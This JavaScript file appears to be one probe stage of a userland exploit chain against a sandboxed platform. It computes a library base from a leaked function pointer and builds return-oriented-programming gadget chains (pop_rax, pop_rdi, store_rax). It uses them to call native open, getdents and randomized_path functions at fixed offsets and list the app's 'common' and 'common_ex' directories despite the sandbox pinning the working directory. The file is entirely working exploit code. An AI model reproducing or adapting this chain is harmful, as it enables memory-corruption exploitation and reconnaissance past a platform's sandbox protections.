// probe173 — list <app>/common and <app>/common_ex without chdir.
//
// probe172's chdir(name) was denied (EINVAL): the sandbox pins the cwd.  Build
// the absolute path in the stage instead:
//   1. randomized_path(0, pbuf, &len) writes the 10-char app name + NUL;
//   2. store_rax writes "/common\0" over the NUL at pbuf+10;
//   3. open(pbuf) + getdents.
// Then store "/common_" + "ex\0" at pbuf+10/pbuf+18 and repeat.
const P173_PATHLEN = 0x100;
const P173_BUF = 0x800;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;

  const RAND_PATH = S(0x1c200); // 602
  const OPEN = S(0x1bed0);      // 5
  const GETDENTS = S(0x1d550);  // 272

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const pbuf = m(P173_PATHLEN);
  const lenp = m(8);
  write64(lenp, P173_PATHLEN);
  const bufA = m(P173_BUF);
  const bufB = m(P173_BUF);

  const store = (addr, value) => ({
    raw: [t.pop_rax, value, t.pop_rdi, addr, t.store_rax],
  });

  const calls = [];
  calls.push({ address: RAND_PATH, args: [0, pbuf, lenp], tag: 'rpath' });

  // pbuf = "<name>" + "/common"
  calls.push({ ...store(pbuf + 10, 0x006e6f6d6d6f632fn), tag: 'sfxA' });
  calls.push({ address: OPEN, args: [pbuf, 0x20000, 0], tag: 'openA' });
  calls.push({ address: GETDENTS, args: [5, bufA, P173_BUF], tag: 'gdA' });

  // pbuf = "<name>" + "/common_ex"
  calls.push({ ...store(pbuf + 10, 0x5f6e6f6d6d6f632fn), tag: 'sfxB0' });
  calls.push({ ...store(pbuf + 18, 0x0000000000007865n), tag: 'sfxB1' });
  calls.push({ address: OPEN, args: [pbuf, 0x20000, 0], tag: 'openB' });
  calls.push({ address: GETDENTS, args: [6, bufB, P173_BUF], tag: 'gdB' });

  calls.push({ address: b + OFFSETS.lk_errno, args: [], tag: 'errno' });

  const outputs = [];
  for (let off = 0; off < 0x100; off += 0x40)
    outputs.push({ tag: 'A' + off.toString(16), addr: bufA + off, length: 64 });
  for (let off = 0; off < 0x100; off += 0x40)
    outputs.push({ tag: 'B' + off.toString(16), addr: bufB + off, length: 64 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
